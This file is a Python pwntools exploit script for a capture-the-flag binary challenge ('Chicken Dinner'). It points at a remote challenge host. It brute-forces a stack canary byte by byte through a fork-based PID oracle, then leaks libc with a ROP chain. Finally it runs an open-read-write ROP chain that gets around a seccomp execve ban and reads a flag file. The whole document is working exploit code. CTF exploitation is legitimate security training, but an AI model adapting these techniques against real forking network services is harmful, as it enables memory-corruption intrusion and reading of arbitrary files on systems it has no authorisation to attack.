#!/usr/bin/env python3
# Chicken Dinner - BoroCTF pwn (300)
#
# Bug: make_speech() -> read(0, buf[rbp-0x90], 0x400): stack BOF, canary-guarded
#   (offset buf->canary = 0x88).
# Seccomp (per make_speech): default ALLOW, KILLs only execve/execveat -> ORW.
# No PIE. menu() bakes rdi/rax helper gadgets into movabs immediates:
#   0x401566 xchg rdi,rax;ret  0x401569 pop rcx;xor rax,rax;ret  0x401573 add rax,rcx;ret
#   0x40101a ret
# Canary re-randomises PER TCP CONNECTION; set_table() prints getpid() then fork()s,
# the CHILD returns to the menu loop and keeps serving (forks share the parent canary).
# Leak the canary byte-by-byte in ONE connection via a fork-survival PID oracle:
#   wrong canary -> __stack_chk_fail -> signal(6) handler writes logs.txt + exit(1):
#   the serving child dies, its parent's wait() resumes serving at a LOWER pid (floor);
#   correct partial canary -> child survives -> next set_table pid > floor.
# Stage1 leaks libc (puts(puts@got)+ret2main); Stage2 ORW /app/flag.txt.
#
# JAIL: ~600s wall-clock per connection (measured) -> the brute MUST fit. Each guess is
# made a single ~0.5s round-trip: send "2\n"+payload, sleep 80ms (so make_speech's read
# consumes the payload before the separate "1\n" packet arrives, avoiding slurp), then
# send "1\n" and read the seat pid.  ~896 guess worst-case ~ 460s, fits the budget.
import sys, re, os, time
from pwn import *

context.arch = "amd64"
context.log_level = "info"

HERE = os.path.dirname(os.path.abspath(__file__))
elf  = ELF(os.path.join(HERE, "dinner_party"), checksec=False)
libc = ELF(os.path.join(HERE, "libc.so.6"), checksec=False)

HOST, PORT = "gbdnqumsoif3.boroctf.com", 11942
BUF = 0x88
SLEEP = 0.06   # gap so make_speech read() consumes payload before "1\n" arrives (tuned)

pop_rcx_xor = 0x401569
add_rax_rcx = 0x401573
xchg_rdi    = 0x401566
ret_g       = 0x40101a
puts_plt = elf.plt["puts"]
puts_got = elf.got["puts"]
main     = elf.symbols["main"]

OFF_POP_RDI     = 0x2a3e5
OFF_POP_RSI     = 0x2be51
OFF_POP_RDX_RBX = 0x904a9

MODE = sys.argv[1] if len(sys.argv) > 1 else "remote"

def set_rdi(v):
    return p64(pop_rcx_xor) + p64(v) + p64(add_rax_rcx) + p64(xchg_rdi)

def conn():
    if MODE == "remote":
        return remote(HOST, PORT, timeout=20)
    return remote("127.0.0.1", 9999, timeout=20)

PROMPT = b"> "

def read_seat(p):
    """consume one 'My assigned seat is: N\\n\\n' + menu, return N (resync-tolerant)."""
    p.recvuntil(b"seat is: ", timeout=12)
    num = p.recvuntil(b"\n", timeout=12)
    p.recvuntil(PROMPT, timeout=12)
    return int(num.strip())

def set_table(p):
    p.send(b"1\n")
    return read_seat(p)

def guess_cycle(p, prefix):
    """one fast oracle round-trip: speech(payload) then set_table; return pid.
    On a rare TCP-coalesce slurp the seat parse fails -> raise to trigger resync."""
    p.send(b"2\n" + b"A" * BUF + prefix)
    time.sleep(SLEEP)
    p.send(b"1\n")
    return read_seat(p)

def resync(p):
    """drain whatever is buffered back to a clean menu prompt."""
    try:
        p.clean(0.3)
    except Exception:
        pass
    # ask for the menu via an invalid choice that just reprints, then anchor on prompt
    p.send(b"9\n")
    p.recvuntil(PROMPT, timeout=12)

def leak_canary(p):
    known = b"\x00"
    p.recvuntil(PROMPT, timeout=12)
    set_table(p)
    floor = set_table(p)
    t0 = time.time()
    for pos in range(1, 8):
        guess = 0
        while guess < 256:
            try:
                cur = guess_cycle(p, known + bytes([guess]))
            except (ValueError, EOFError) as e:
                if isinstance(e, EOFError):
                    log.failure("connection died at byte %d guess %#x (+%.0fs)",
                                pos, guess, time.time() - t0)
                    return None
                # TCP-coalesce slurp -> resync and RETRY the same guess
                resync(p)
                floor = set_table(p)       # re-establish floor cleanly
                continue
            if cur > floor:                # serving child survived -> byte correct
                known += bytes([guess])
                log.info("canary[%d]=0x%02x pid=%d  %s  (+%.0fs)",
                         pos, guess, cur, known.hex(), time.time() - t0)
                floor = cur
                break
            floor = cur
            guess += 1
        else:
            log.failure("byte %d not found", pos)
            return None
    canary = u64(known)
    log.success("CANARY = %#018x  (brute %.0fs)", canary, time.time() - t0)
    open(os.path.join(HERE, "canary.txt"), "w").write(hex(canary))
    return canary

def exploit():
    p = conn()
    canary = leak_canary(p)
    if canary is None:
        return None

    # ---- stage 1: leak libc via puts(puts@got) then ret2main ----
    rop1 = set_rdi(puts_got) + p64(ret_g) + p64(puts_plt) + p64(main)
    p.send(b"2\n")
    p.recvuntil(b"make a speech!\n", timeout=12)
    p.send(b"A" * BUF + p64(canary) + p64(0) + rop1)
    line = p.recvuntil(b"\n", timeout=12)
    leak = line[:-1]
    log.info("leak bytes (%d): %r", len(leak), leak)
    puts_libc = u64(leak.ljust(8, b"\x00")[:8])
    libc.address = puts_libc - libc.symbols["puts"]
    log.info("puts=%#x libc_base=%#x", puts_libc, libc.address)
    if (libc.address & 0xfff) != 0:
        log.failure("leak misaligned base=%#x (%d bytes)", libc.address, len(leak))
        return None
    p.recvuntil(PROMPT, timeout=12)

    pop_rdi     = libc.address + OFF_POP_RDI
    pop_rsi     = libc.address + OFF_POP_RSI
    pop_rdx_rbx = libc.address + OFF_POP_RDX_RBX
    read_f  = libc.symbols["read"]
    open_f  = libc.symbols["open"]
    write_f = libc.symbols["write"]
    bss = elf.bss(0x500)

    def orw():
        # read(0, bss, 64)  <- path string from stdin
        r  = p64(ret_g)
        r += p64(pop_rdi)+p64(0)+p64(pop_rsi)+p64(bss)+p64(pop_rdx_rbx)+p64(64)+p64(0)+p64(read_f)
        # open(bss, 0)  -> fd in rax
        r += p64(pop_rdi)+p64(bss)+p64(pop_rsi)+p64(0)+p64(pop_rdx_rbx)+p64(0)+p64(0)+p64(open_f)
        # rdi <- rax (the REAL fd, no fd==3 assumption) via binary xchg rdi,rax
        r += p64(xchg_rdi)
        # read(fd, bss+0x200, 256)  -- rdi already = fd
        r += p64(pop_rsi)+p64(bss+0x200)+p64(pop_rdx_rbx)+p64(256)+p64(0)+p64(read_f)
        # write(1, bss+0x200, 256)
        r += p64(pop_rdi)+p64(1)+p64(pop_rsi)+p64(bss+0x200)+p64(pop_rdx_rbx)+p64(256)+p64(0)+p64(write_f)
        r += p64(main)
        return r

    # try several candidate flag paths (cheap: each is one speech, same connection)
    candidates = [b"/app/flag.txt", b"flag.txt", b"./flag.txt", b"/flag.txt",
                  b"/flag", b"/srv/app/flag.txt", b"app/flag.txt", b"../flag.txt",
                  b"/home/flag.txt", b"/app/flag", b"flag"]
    for path in candidates:
        p.send(b"2\n"); p.recvuntil(b"make a speech!\n", timeout=12)
        p.send(b"A" * BUF + p64(canary) + p64(0) + orw())
        time.sleep(0.3)
        p.send((path + b"\x00").ljust(64, b"\x00"))
        out = p.recvrepeat(2.0)
        printable = bytes(c for c in out if 32 <= c < 127)
        log.info("path %-18r -> %r", path, printable[:60])
        m = re.search(rb"(boroCTF|grey|flag)\{[^}]*\}", out)
        if m:
            flag = m.group().decode()
            log.success("FLAG: %s", flag)
            open(os.path.join(HERE, "flag_out.txt"), "w").write(flag + "\n")
            return flag
        # resync to a clean prompt before next path
        try:
            p.clean(0.2); p.send(b"9\n"); p.recvuntil(PROMPT, timeout=12)
        except Exception:
            break
    log.failure("no flag from any candidate path")
    return None

if __name__ == "__main__":
    f = exploit()
    print("RESULT:", f)
